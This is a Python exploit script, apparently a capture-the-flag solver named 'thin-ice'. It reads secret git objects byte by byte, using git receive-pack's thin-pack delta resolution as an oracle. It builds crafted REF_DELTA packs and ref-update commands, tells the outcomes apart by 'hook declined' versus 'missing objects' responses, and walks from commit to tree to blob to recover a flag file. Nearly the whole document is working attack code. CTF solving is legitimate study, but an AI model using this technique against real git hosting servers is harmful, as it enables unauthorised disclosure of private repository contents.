#!/usr/bin/env python3
"""
thin-ice solver.

Primitive: git receive-pack accepts thin packs. A REF_DELTA whose base is an
existing repo object (by SHA) is resolved server-side. If we make the delta
produce an object whose content embeds one byte of the *secret* object, then a
ref-update command whose new_oid is the SHA of a *guessed* object either:
  - resolves + passes the connectivity check -> reaches the update hook -> "hook declined"
  - is absent -> "missing necessary objects"
That is a per-byte content oracle for any object whose SHA we know.
Chain: commit -> tree -> blob -> flag.
"""
import sys, os, re, time, socket, hashlib, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from githarness import make_obj, make_pack, pkt, flush

EMPTY_TREE = '4b825dc642cb6eb9a060e54bf8d69288fbee4904'
HEXD = '0123456789abcdef'

# commit template (author/committer fixed by entrypoint, date 2004-10-04T00:00:00Z)
COMMIT_LEN = len(b"tree " + b"0"*40 +
    b"\nauthor losfuzzys <mail@losfuzzys.net> 1096848000 +0000"
    b"\ncommitter losfuzzys <mail@losfuzzys.net> 1096848000 +0000\n\ntest.\n")

def enc(n):
    b=bytearray()
    while True:
        x=n&0x7f;n>>=7
        if n:b.append(x|0x80)
        else:b.append(x);break
    return bytes(b)
def delta(ss,ds,body): return enc(ss)+enc(ds)+body
def copy(off,ln):
    cmd=0x80; args=bytearray()
    for sh,m in [(0,0x01),(8,0x02),(16,0x04),(24,0x08)]:
        v=(off>>sh)&0xff
        if v: cmd|=m; args.append(v)
    for sh,m in [(0,0x10),(8,0x20),(16,0x40)]:
        v=(ln>>sh)&0xff
        if v: cmd|=m; args.append(v)
    if ln==0x10000: cmd=0x80
    return bytes([cmd])+bytes(args)
def ins(d):
    assert 0 < len(d) < 0x80, len(d)
    return bytes([len(d)])+d
def osha(typ, data):
    return hashlib.sha1(b'%s %d\0'%(typ,len(data))+data).hexdigest()
def cmdline(old,new,ref):
    return pkt(('%s %s %s\0report-status'%(old,new,ref)).encode())

def demux_sideband(data: bytes) -> bytes:
    """If the stream is side-band framed, strip channel/length headers."""
    if not (data.startswith(b'00') or b'ERR ' in data[:80]):
        return data
    out=bytearray(); i=0
    while i+4 <= len(data):
        hdr=data[i:i+4]
        try: n=int(hdr,16)
        except ValueError:
            out+=data[i:]; break
        if n==0:
            i+=4; continue
        if n<4 or i+n>len(data):
            out+=data[i:]; break
        chunk=data[i+4:i+n]
        if chunk[:1] in (b'\x01', b'\x02', b'\x03'):
            out+=chunk[1:]
        else:
            out+=chunk
        i+=n
    return bytes(out)

class Oracle:
    def __init__(self, push, log=print):
        self.push = push      # push(payload_bytes) -> response_bytes
        self.log = log

    def _run(self, objs, cmds, tag):
        payload = b''.join(cmds) + flush() + (make_pack(objs) if objs else b'')
        resp = self.push(payload)
        s = resp.decode('latin1')
        return s

    @staticmethod
    def _hits(s, meta):
        out={}
        for ref,i,c in meta:
            if re.search(r'ng %s hook declined' % re.escape(ref), s):
                out[i]=c
        return out

    def read_bytes(self, base_hex, base_len, positions, charset, mk, typ, tag):
        """mk(i, byte) -> (object_content). returns {i: byte}"""
        objs=[]
        for i in positions:
            # delta: PREFIX + byte(i) + SUFFIX
            pre,suf = mk(i, None)
            body = ins(pre)+copy(i,1)+ins(suf)
            objs.append(make_obj(7, delta(base_len, len(pre)+1+len(suf), body),
                                 base=bytes.fromhex(base_hex)))
        cmds=[]; meta=[]
        for i in positions:
            for c in charset:
                pre,suf = mk(i, None)
                content = pre + bytes([c]) + suf
                new = osha(typ, content)
                ref = 'refs/heads/%s_%d_%d' % (tag, i, c)
                meta.append((ref,i,c)); cmds.append(cmdline('0'*40, new, ref))
        s = self._run(objs, cmds, tag)
        return self._hits(s, meta)

    # ---- phases -------------------------------------------------------
    def read_commit_tree_sha(self, commit, positions=range(5,45), commit_len=COMMIT_LEN):
        def mk(i, _):
            pre = (b"tree "+EMPTY_TREE.encode()+
                   b"\nauthor x <x@x> 0 +0000\ncommitter x <x@x> 0 +0000\n\n"
                   b"p%d=" % i)
            return pre, b"\n"
        objs_extra=[make_obj(2, b'')]
        # patch: read_bytes builds objs; add empty tree
        res={}
        for chunk in [list(positions)]:
            pass
        # do it manually to include the empty-tree literal
        objs=[make_obj(2, b'')]
        meta=[]; cmds=[]
        for i in positions:
            pre,suf=mk(i,None)
            objs.append(make_obj(7, delta(commit_len, len(pre)+1+len(suf),
                            ins(pre)+copy(i,1)+ins(suf)), base=bytes.fromhex(commit)))
        for i in positions:
            for c in HEXD:
                pre,suf=mk(i,None); content=pre+bytes([ord(c)])+suf
                new=osha(b'commit',content); ref='refs/heads/A%d_%d'%(i,ord(c))
                meta.append((ref,i,c)); cmds.append(cmdline('0'*40,new,ref))
        s=self._run(objs,cmds,'A')
        got=self._hits(s, meta)
        tree=''.join(got.get(i,'?') for i in positions)
        return tree

    def read_tree_blob_sha(self, tree_hex, positions=range(16,36)):
        def mk(i,_):
            pre=b"160000 s%d\0"%i
            return pre, b'\x11'*19
        got=self.read_bytes(tree_hex, 36, list(positions), list(range(256)),
                            mk, b'tree', 'B')
        return bytes(got.get(i,0) for i in positions)

    def blob_length(self, blob_hex, hi=400):
        """delta applies iff declared src_size == actual size -> linear scan."""
        for n in range(1, hi+1):
            o=make_obj(7, delta(n,1,ins(b'x')), base=bytes.fromhex(blob_hex))
            new=osha(b'blob',b'x')
            s=self._run([o],[cmdline('0'*40,new,'refs/heads/LEN')],'L')
            if 'unpack ok' in s:
                self.log('[+] blob length = %d' % n)
                return n
        raise RuntimeError('length not found')

    def read_blob(self, blob_hex, length, positions):
        def mk(i,_):
            return b"@%d@"%i, b"@"
        cs=list(range(32,127))
        got=self.read_bytes(blob_hex, length, list(positions), cs, mk, b'blob','D')
        missing=[i for i in positions if i not in got]
        if missing:
            got2=self.read_bytes(blob_hex, length, missing, list(range(256)), mk, b'blob','E')
            got.update(got2)
        return bytes(got.get(i,0) for i in positions)

# ---------------- local test driver ----------------
def local_push(rep):
    def push(payload):
        p=subprocess.Popen(['git','receive-pack',rep],stdin=subprocess.PIPE,
                           stdout=subprocess.PIPE,stderr=subprocess.PIPE)
        req=b''
        out,err=p.communicate(req+payload,timeout=60)
        return out
    return push

if __name__=='__main__':
    rep=sys.argv[1] if len(sys.argv)>1 else '/tmp/rep0'
    commit=subprocess.check_output(['git','-C',rep,'rev-parse','refs/heads/main']).decode().strip()
    print('COMMIT_LEN =', COMMIT_LEN, 'commit =', commit)
    o=Oracle(local_push(rep))
    tree=o.read_commit_tree_sha(commit)
    print('tree sha (recovered):', tree)
    real_tree=subprocess.check_output(['git','-C',rep,'rev-parse','refs/heads/main^{tree}']).decode().strip()
    print('tree sha (real)     :', real_tree, 'MATCH' if tree==real_tree else 'MISMATCH')
    blob=o.read_tree_blob_sha(tree).hex()
    real_blob=subprocess.check_output(['git','-C',rep,'rev-parse','refs/heads/main:flag.txt']).decode().strip()
    print('blob sha (recovered):', blob)
    print('blob sha (real)     :', real_blob, 'MATCH' if blob==real_blob else 'MISMATCH')
    n=o.blob_length(blob)
    print('blob length:', n)
    real_len=len(subprocess.check_output(['git','-C',rep,'cat-file','blob',real_blob]))
    print('real length:', real_len)
    flag=o.read_blob(blob, n, list(range(n)))
    print('FLAG:', flag)
